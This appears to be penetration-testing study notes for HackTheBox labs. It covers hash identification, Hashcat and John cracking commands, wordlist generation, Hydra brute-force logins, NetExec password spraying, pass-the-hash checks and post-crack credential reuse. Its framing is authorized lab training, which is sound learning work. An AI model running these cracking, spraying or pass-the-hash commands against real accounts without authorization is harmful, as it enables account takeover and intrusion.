# 09 — Password Cracking & Online Attacks

Covers hash identification, Hashcat/John usage, wordlist generation, Hydra/NetExec spraying, and lockout-safe online attacks.

> Only run online attacks against HTB lab targets or systems you are authorized to test. Always check the lockout policy before spraying AD accounts.

---

## 1. Identify the Hash

```bash
hashid -m hash.txt
hash-identifier
cat hash.txt
```

Look at the prefix/length too:

| Prefix / Form | Likely type | Hashcat `-m` |
|---|---|---|
| 32 hex | MD5 / NTLM | `0` / `1000` |
| 40 hex | SHA1 | `100` |
| 64 hex | SHA256 | `1400` |
| 128 hex | SHA512 | `1700` |
| `$1$...` | md5crypt | `500` |
| `$5$...` | sha256crypt | `7400` |
| `$6$...` | sha512crypt | `1800` |
| `$2a$` / `$2b$` / `$2y$` | bcrypt | `3200` |
| `aad3b435...:31d6cfe0...` | LM:NT (empty LM) | `1000` |
| `user::DOMAIN:...:...` (NetNTLMv2) | NetNTLMv2 | `5600` |
| `user::DOMAIN:...` (NetNTLMv1) | NetNTLMv1 | `5500` |
| `$krb5asrep$23$...` | AS-REP etype 23 | `18200` |
| `$krb5tgs$23$...` | Kerberoast TGS etype 23 | `13100` |
| `$krb5tgs$17$...` / `$krb5tgs$18$...` | AES TGS | `19600` / `19700` |
| `$krb5asrep$17$...` / `$krb5asrep$18$...` | AES AS-REP | `19800` / `19900` |
| `eyJ...` (JWT) | JWT HMAC | `16500` |
| KeePass `.kdbx` | KeePass | `13400` |
| 7-Zip archive | 7-Zip | `11600` |
| RAR3-hp / RAR5 | RAR | `12500` / `13000` |
| MS Office 2007 / 2010 / 2013 | Office | `9400` / `9500` / `9600` |

---

## 2. Wordlists & Custom Lists

```bash
# RockYou (Kali)
ls -la /usr/share/wordlists/rockyou.txt* 
sudo gunzip /usr/share/wordlists/rockyou.txt.gz     # if still gzipped

# SecLists passwords
ls /usr/share/seclists/Passwords/Common-Credentials/
ls /usr/share/seclists/Passwords/Leaked-Databases/
ls /usr/share/seclists/Usernames/
```

**Build a custom wordlist from the target website:**

```bash
cewl -d 3 -m 5 -w web/words.txt http://$TARGET --with-numbers
```

**Mutate with Hashcat rules:**

```bash
hashcat --stdout web/words.txt -r /usr/share/hashcat/rules/best64.rule > web/words-best64.txt
# Use rules directly on the fly (preferred):
hashcat -m 1000 hashes.txt web/words.txt -r /usr/share/hashcat/rules/best64.rule
```

**Crunch patterns:**

```bash
# 4 lowercase letters + "2024" (8 chars)
crunch 8 8 -t '@@@@2024' -o web/crunch.txt
# 6-8 chars from a custom charset
crunch 6 8 -f /usr/share/crunch/charset.lst mixalpha-numeric -o web/crunch.txt
```

**Username variants:**

```bash
# username-anarchy: https://github.com/urbanadventurer/username-anarchy
./username-anarchy -i web/names.txt > web/users.txt
```

**Try smart candidates first:** username as password, `username123`, `CompanyName2024!`, `Password1`, `Welcome1`, seasonal patterns, and anything leaked in configs/descriptions.

---

## 3. Hashcat

```bash
# NTLM straight dictionary + rules
hashcat -m 1000 -a 0 ntlm.txt /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule -O

# AS-REPRoast
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt

# Kerberoast
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt

# NetNTLMv2 (Responder capture)
hashcat -m 5600 netntlmv2.txt /usr/share/wordlists/rockyou.txt

# Linux shadow hashes
hashcat -m 1800 shadow.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Brute force / masks
hashcat -m 1000 -a 3 ntlm.txt ?d?d?d?d?d?d?d?d
hashcat -m 0 -a 3 md5.txt '?u?l?l?l?l?d?d?d?d'

# Hybrid: wordlist + mask / mask + wordlist
hashcat -m 1000 -a 6 ntlm.txt /usr/share/wordlists/rockyou.txt ?d?d?d
hashcat -m 1000 -a 7 ntlm.txt ?d?d?d /usr/share/wordlists/rockyou.txt
```

Useful options:

```bash
--show                     # print cracked results: hashcat -m 1000 hashes.txt --show
--username                 # hashes are in user:hash format
-w 3                       # workload profile (1-4)
-O                         # optimized kernels (faster, password length limit)
--session htb --restore    # resume long sessions
--potfile-disable          # ignore/avoid potfile (clean runs)
--force                    # only if you get an OpenCL/device warning
-r /usr/share/hashcat/rules/best64.rule
```

**Modes recap:** `-a 0` straight (dict), `-a 1` combinator, `-a 3` brute-force/mask, `-a 6` hybrid wordlist+mask, `-a 7` hybrid mask+wordlist.

**Cracking tips**

- **Don't crack what you can use directly:** NTLM hashes work for Pass-the-Hash (`evil-winrm -H`, `impacket-psexec -hashes`, `nxc ... -H`).
- Try target-specific words (`cewl` + rules) before huge generic lists.
- bcrypt (`3200`) is slow: exhaust other paths (configs, password reuse) before long bcrypt runs.
- In a VM without GPU, Hashcat can be very slow. Use small focused lists/rules; John on CPU is a fallback.

---

## 4. John the Ripper

```bash
# Auto-detect format
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Specify format (list: john --list=formats | grep -i <type>)
john --format=raw-sha256 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --format=sha512crypt --wordlist=/usr/share/wordlists/rockyou.txt shadow.txt
john --show hashes.txt
```

**`*2john` converters for protected files:**

```bash
ssh2john id_rsa > ssh.hash && john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
zip2john archive.zip > zip.hash && john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
rar2john archive.rar > rar.hash && john --wordlist=/usr/share/wordlists/rockyou.txt rar.hash
7z2john.pl archive.7z > 7z.hash && john --wordlist=/usr/share/wordlists/rockyou.txt 7z.hash
keepass2john database.kdbx > kp.hash && john --wordlist=/usr/share/wordlists/rockyou.txt kp.hash
office2john.py document.docx > office.hash && john --wordlist=/usr/share/wordlists/rockyou.txt office.hash
pdf2john.pl file.pdf > pdf.hash && john --wordlist=/usr/share/wordlists/rockyou.txt pdf.hash
```

**Linux `/etc/passwd` + `/etc/shadow`:**

```bash
unshadow passwd.txt shadow.txt > unshadowed.txt
john --wordlist=/usr/share/wordlists/rockyou.txt unshadowed.txt
```

---

## 5. Online Brute Force — Hydra

```bash
# SSH
hydra -l admin -P /usr/share/wordlists/rockyou.txt $TARGET ssh -f -t 4
hydra -L web/users.txt -P pass.txt $TARGET ssh -f -t 4

# FTP
hydra -L web/users.txt -P pass.txt ftp://$TARGET -f -t 4

# HTTP POST login form
hydra -l admin -P /usr/share/wordlists/rockyou.txt $TARGET http-post-form \
  "/login.php:username=^USER^&password=^PASS^:F=Invalid username or password" -f -t 20

# HTTPS form
hydra -l admin -P pass.txt $TARGET https-post-form \
  "/login:user=^USER^&pass=^PASS^:F=Invalid" -f -S

# MySQL / PostgreSQL
hydra -L web/users.txt -P pass.txt $TARGET mysql -f -t 4
hydra -L web/users.txt -P pass.txt $TARGET postgres -f -t 4

# VNC / SMTP / POP3
hydra -P pass.txt $TARGET vnc -f -t 4
hydra -L web/users.txt -P pass.txt $TARGET smtp -f -t 4
```

How `http-post-form` works: `"/path:POST_BODY:FAIL_CONDITION"`. Use `F=text` for a failure string or `S=text` for a success string. If the response always returns 200, use a unique failure string or switch to `ffuf` with `-fs <size>` for finer control:

```bash
curl -s -X POST -d "username=admin&password=wrong" http://$TARGET/login.php | wc -c
ffuf -u http://$TARGET/login.php -X POST \
  -d "username=admin&password=FUZZ" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -w /usr/share/wordlists/rockyou.txt -mc 200 -fs <INVALID_SIZE>
```

For custom headers/cookies/JSON, build the request in Burp/curl + ffuf instead of forcing Hydra.

---

## 6. NetExec (nxc) — Checking & Spraying

```bash
# Test a single credential
nxc smb $TARGET -u $U -p "$P"
nxc winrm $TARGET -u $U -p "$P"
nxc rdp $TARGET -u $U -p "$P"
nxc ssh $TARGET -u $U -p "$P"
nxc ldap $DC -u "$U@$DOMAIN" -p "$P" -d $DOMAIN
nxc mssql $TARGET -u sa -p "$P" --local-auth
nxc ftp $TARGET -u $U -p "$P"

# Password spraying: ONE password against a user list
nxc smb $TARGET -u web/users.txt -p 'Password123' --continue-on-success
nxc smb $DC -u web/users.txt -p 'Password123' -d $DOMAIN --continue-on-success
nxc ldap $DC -u web/users.txt -p 'Password123' -d $DOMAIN --continue-on-success
nxc winrm $TARGET -u web/users.txt -p 'Password123' --continue-on-success
nxc rdp $TARGET -u web/users.txt -p 'Password123' --continue-on-success

# Pass-the-Hash verification
nxc smb $TARGET -u Administrator -H <NTHASH>
nxc winrm $TARGET -u Administrator -H <NTHASH>
nxc ldap $DC -u $U -H <NTHASH> -d $DOMAIN
```

`Pwn3d!` in the output means the credentials have local admin rights on that host. `--continue-on-success` keeps trying after a hit.

**Lockout policy check (do this before AD spraying):**

```bash
nxc smb $DC -u $U -p $P --pass-pol
```

If the threshold is low, spray at most `threshold - 1` attempts per account, wait for the observation window, or avoid spraying entirely and use Kerberoast/AS-REPRoast/ACL paths instead.

---

## 7. What to Do With Each Hash Type

| Hash | Fastest path |
|---|---|
| NTLM (from `secretsdump`, SAM, Mimikatz) | Pass-the-Hash first; crack `-m 1000` only if needed for other services |
| NetNTLMv2 (Responder) | Crack `-m 5600` (relaying is an alternative in AD) |
| NetNTLMv1 | Crack `-m 5500` or try relay |
| AS-REP (`$krb5asrep$23$`) | `hashcat -m 18200` |
| Kerberoast TGS (`$krb5tgs$23$`) | `hashcat -m 13100` (AES: 19700 / 19600) |
| Linux shadow `$6$` | `hashcat -m 1800` + rules; `john` |
| SSH private key passphrase | `ssh2john` → `john` |
| JWT HMAC secret | `hashcat -m 16500 jwt.txt rockyou.txt` |
| KeePass / archives / office docs | `*2john` → John, or Hashcat mode in the table |

---

## 8. Post-Crack Actions

1. Add cracked passwords to your credentials table.
2. Try **every** cracked password against: other users (spraying), SSH, SMB, WinRM, RDP, web admin panels, databases, FTP.
3. Check for password reuse on domain accounts (`nxc` against the DC, WinRM, RDP).
4. If you got a hash from one box, try Pass-the-Hash against other boxes before cracking.
5. Document where the hash came from and what it unlocked.
